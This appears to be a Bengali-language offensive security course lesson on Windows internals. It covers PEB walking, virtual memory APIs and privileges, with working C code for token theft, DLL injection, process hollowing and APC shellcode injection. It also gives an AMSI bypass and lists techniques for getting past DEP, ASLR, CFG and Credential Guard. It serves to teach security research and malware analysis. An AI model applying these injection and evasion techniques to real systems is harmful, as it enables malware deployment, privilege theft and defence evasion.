# ক্লাস ০৭: Windows Internals for Hackers — প্রক্রিয়া, মেমোরি ও সিকিউরিটি 🪟

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** C/C++, Windows API basics, Assembly

---

## 🎯 এই ক্লাসে যা শিখবেন

- Windows Process ও Thread internals
- Windows Object Manager ও Handle
- Windows Memory Management (Virtual Memory)
- Token, Privilege ও Integrity Level
- Windows Security mechanisms (ASLR, DEP, CFG)
- Process Injection techniques

---

## ১. Windows Process Architecture

```
Process কাঠামো ভেতর থেকে:

EPROCESS (Executive Process Block) — Kernel structure
├── PID, PPID
├── ImageFileName
├── Token → Process এর security credentials
├── PEB (Process Environment Block) — User space
│   ├── Ldr → Loaded modules list (DLL)
│   ├── ProcessParameters → cmdline, environment
│   └── Heap → Process heaps
│
Thread (ETHREAD):
├── TID
├── TEB (Thread Environment Block)
│   └── Stack pointer, TLS
└── Kernel stack
```

```c
// PEB ম্যানুয়ালি পড়ুন (WinAPI ছাড়া)
#include <windows.h>
#include <winternl.h>

void read_peb() {
    // PEB address (x64): GS:[0x60]
    PPEB peb;
    __asm__ volatile ("movq %%gs:0x60, %0" : "=r"(peb));

    // অথবা NtCurrentPeb():
    peb = NtCurrentPeb();

    printf("ImageBaseAddress: %p\n", peb->Reserved4[1]);
    printf("NtGlobalFlag: %lu\n", *(DWORD*)((BYTE*)peb + 0xBC));

    // Loaded modules (DLL list):
    PPEB_LDR_DATA ldr = peb->Ldr;
    LIST_ENTRY *first = ldr->InMemoryOrderModuleList.Flink;
    LIST_ENTRY *entry = first;
    do {
        PLDR_DATA_TABLE_ENTRY mod =
            CONTAINING_RECORD(entry, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        wprintf(L"Module: %s @ %p\n",
            mod->FullDllName.Buffer, mod->DllBase);
        entry = entry->Flink;
    } while (entry != first);
}
```

---

## ২. Windows Memory — Virtual Address Space

```
x64 Windows Process Memory Layout:
0x0000000000000000  Null page (→ access violation)
0x0000000000010000  User Space begins
  ...
  Stack (grows down)
  Heap (grows up)
  PE Image (0x140000000 typically)
  DLLs (ntdll, kernel32, etc.)
  ...
0x00007FFFFFFFFFFF  User Space ends
── Kernel ──────────────────────────────
0xFFFF800000000000  Kernel Space begins
  ntoskrnl.exe
  Drivers
  Paged/Non-paged pool
0xFFFFFFFFFFFFFFFF
```

### Virtual Memory API

```c
// Virtual memory allocate করুন
LPVOID addr = VirtualAlloc(
    NULL,              // কোথায় allocate (NULL = OS decide)
    0x1000,            // size (1 page = 4096 bytes)
    MEM_COMMIT | MEM_RESERVE,
    PAGE_EXECUTE_READWRITE  // rwx permission
);

// Protection পরিবর্তন:
DWORD old_protect;
VirtualProtect(addr, 0x1000, PAGE_READWRITE, &old_protect);

// Memory মুক্ত করুন:
VirtualFree(addr, 0, MEM_RELEASE);

// অন্য process এ memory পড়ুন:
HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);
ReadProcessMemory(proc, (LPCVOID)addr, buf, size, &bytes_read);
WriteProcessMemory(proc, (LPVOID)addr, shellcode, size, &bytes_written);
```

---

## ৩. Windows Token ও Privilege Escalation

```c
// Token = Process/Thread এর "security ID card"
// ├── SID (Security Identifier) — user identity
// ├── Privileges — কী করতে পারে
// └── Integrity Level — Low/Medium/High/System

// Token দেখুন:
HANDLE token;
OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);

TOKEN_ELEVATION elevation;
DWORD size;
GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &size);
printf("Elevated: %d\n", elevation.TokenIsElevated);

// Privilege যোগ করুন (যদি SeDebugPrivilege পাওয়া থাকে):
LUID luid;
LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid);

TOKEN_PRIVILEGES tp = {1, {luid, SE_PRIVILEGE_ENABLED}};
AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), NULL, NULL);
```

### Token Impersonation (Lateral Movement)

```c
// অন্য process এর token চুরি করুন → তাদের privilege নিন
// (Administrator privilege দরকার)

HANDLE victim_proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, target_pid);
HANDLE victim_token;
OpenProcessToken(victim_proc, TOKEN_DUPLICATE | TOKEN_IMPERSONATE, &victim_token);

// Token duplicate করুন:
HANDLE dup_token;
DuplicateTokenEx(victim_token, TOKEN_ALL_ACCESS, NULL,
    SecurityImpersonation, TokenPrimary, &dup_token);

// নতুন process অন্যজনের token দিয়ে শুরু করুন:
STARTUPINFO si = {};
PROCESS_INFORMATION pi;
CreateProcessWithTokenW(dup_token, 0, L"C:\\Windows\\System32\\cmd.exe",
    NULL, 0, NULL, NULL, &si, &pi);
```

---

## ৪. Process Injection Techniques

### Classic DLL Injection

```c
// target process এ DLL load করুন
HANDLE target = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);

// DLL path target process এ লিখুন
LPVOID remote_mem = VirtualAllocEx(target, NULL, MAX_PATH,
    MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(target, remote_mem, dll_path, strlen(dll_path)+1, NULL);

// LoadLibraryA চালান target process এ
LPVOID loadlib = GetProcAddress(GetModuleHandle("kernel32.dll"), "LoadLibraryA");
HANDLE thread = CreateRemoteThread(target, NULL, 0,
    (LPTHREAD_START_ROUTINE)loadlib, remote_mem, 0, NULL);
WaitForSingleObject(thread, INFINITE);
```

### Process Hollowing (Advanced Evasion)

```c
// Legitimate process শুরু করুন suspended state এ
// তারপর memory পরিষ্কার করে malicious code বসান

STARTUPINFO si = {};
PROCESS_INFORMATION pi;
// SUSPENDED process শুরু করুন:
CreateProcess("C:\\Windows\\System32\\svchost.exe", NULL, NULL, NULL,
    FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);

// Process এর base image unmap করুন:
typedef NTSTATUS (WINAPI *NtUnmapViewOfSection_t)(HANDLE, PVOID);
NtUnmapViewOfSection_t NtUnmapViewOfSection =
    (NtUnmapViewOfSection_t)GetProcAddress(GetModuleHandle("ntdll.dll"),
    "NtUnmapViewOfSection");
NtUnmapViewOfSection(pi.hProcess, image_base);

// নতুন PE image allocate করে লিখুন:
LPVOID new_image = VirtualAllocEx(pi.hProcess, (LPVOID)preferred_base,
    image_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
WriteProcessMemory(pi.hProcess, new_image, malware_pe, image_size, NULL);

// Entry point update করুন এবং resume করুন:
// (Context এর RCX register = entry point)
GetThreadContext(pi.hThread, &ctx);
ctx.Rcx = (DWORD64)entry_point;
SetThreadContext(pi.hThread, &ctx);
ResumeThread(pi.hThread);
```

### Shellcode Injection via APC Queue

```c
// APC (Asynchronous Procedure Call) — thread execution এর queue
// Alertable thread এর queue তে shellcode inject করুন

HANDLE target = OpenProcess(PROCESS_ALL_ACCESS, FALSE, target_pid);

// Shellcode লিখুন:
LPVOID sc_addr = VirtualAllocEx(target, NULL, shellcode_len,
    MEM_COMMIT, PAGE_EXECUTE_READWRITE);
WriteProcessMemory(target, sc_addr, shellcode, shellcode_len, NULL);

// Target process এর threads iterate করুন:
HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
THREADENTRY32 te = {sizeof(te)};
Thread32First(snapshot, &te);
do {
    if (te.th32OwnerProcessID == target_pid) {
        HANDLE thread = OpenThread(THREAD_SET_CONTEXT, FALSE, te.th32ThreadID);
        // APC queue তে shellcode যোগ করুন:
        QueueUserAPC((PAPCFUNC)sc_addr, thread, 0);
        // Thread যদি alertable state এ থাকে → shellcode চলবে!
    }
} while (Thread32Next(snapshot, &te));
```

---

## ৫. Windows Defender ও AMSI Bypass

```csharp
// AMSI (Antimalware Scan Interface) — PowerShell/C# scan করে
// Bypass: amsi.dll এর AmsiScanBuffer function patch করুন

// Method 1: Memory Patch (PowerShell)
$AmsiUtils = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$AmsiContext = $AmsiUtils.GetField('amsiContext','NonPublic,Static')
$AmsiSession = $AmsiUtils.GetField('amsiSession','NonPublic,Static')

// Method 2: Reflection (C#)
var asm = Assembly.LoadFrom("System.Management.Automation.dll");
var amsi = asm.GetType("System.Management.Automation.AmsiUtils");
amsi.GetField("amsiInitFailed", BindingFlags.NonPublic | BindingFlags.Static)
    .SetValue(null, true);  // AMSI disabled!

// Method 3: Native patch (Win32)
// amsi.dll base খুঁজুন, AmsiScanBuffer offset থেকে
// প্রথম কয়েক byte XOR বা RET দিয়ে patch করুন
```

---

## ৬. Windows Security Architecture

```
Windows Security Mechanisms:
├── ASLR: Address Space Layout Randomization
│   - Stack, Heap, DLL address random
│   - Bypass: info leak + brute force
│
├── DEP/NX: Data Execution Prevention
│   - NX bit → data region execute করা যায় না
│   - Bypass: ROP chains
│
├── CFG (Control Flow Guard):
│   - Indirect call target validate করে
│   - Bypass: CFG-exempt function, JOP gadgets
│
├── Exploit Guard / ACG:
│   - Code integrity policy
│   - Memory allocation protection
│
├── Credential Guard:
│   - LSASS Hyper-V protected process
│   - Mimikatz কাজ করে না!
│   - Bypass: ntds.dit dump, DCSync
│
└── VBS (Virtualization-Based Security):
    - Kernel + LSASS Hyper-V isolated
    - Device Guard, Credential Guard
```

---

## ৭. Process Monitor ও Analysis Tools

```powershell
# Sysinternals Suite — Windows internals debugging এর সেরা tools

# Process Monitor (procmon.exe):
# - Registry, File, Network, Process activity monitor করুন
# - Filter: Process Name → malware.exe
# - কী files create করছে, কোন registry কী লিখছে দেখুন

# Process Explorer (procexp.exe):
# - Process tree, DLL list, handle তালিকা
# - Verify process signature (legitimate বা malicious?)
# - Strings দেখুন (malicious string?)

# Autoruns (autoruns.exe):
# - Persistence location সব দেখুন
# - startup, scheduled tasks, services, registry run keys

# WinObj:
# - Windows Object Manager namespace দেখুন

# handles.exe:
handles -p malware.exe   # কোন handle আছে দেখুন

# strings.exe:
strings -a malware.exe | findstr http
```

---

## ✅ চেকলিস্ট

- [ ] PEB structure ম্যানুয়ালি পড়তে পারি
- [ ] Process virtual memory layout বুঝি
- [ ] Token ও privilege escalation বুঝি
- [ ] DLL injection সফলভাবে করেছি
- [ ] Process Hollowing concept বুঝি
- [ ] AMSI bypass পদ্ধতি জানি
- [ ] Windows security mechanisms (DEP/ASLR/CFG) বুঝি
- [ ] Sysinternals tools দিয়ে process analyze করতে পারি

---

[⬅️ Class 06: IDA Pro](class-06.md) | [🏠 হোম](README.md) | [➡️ Class 08: Malware Analysis](class-08.md)
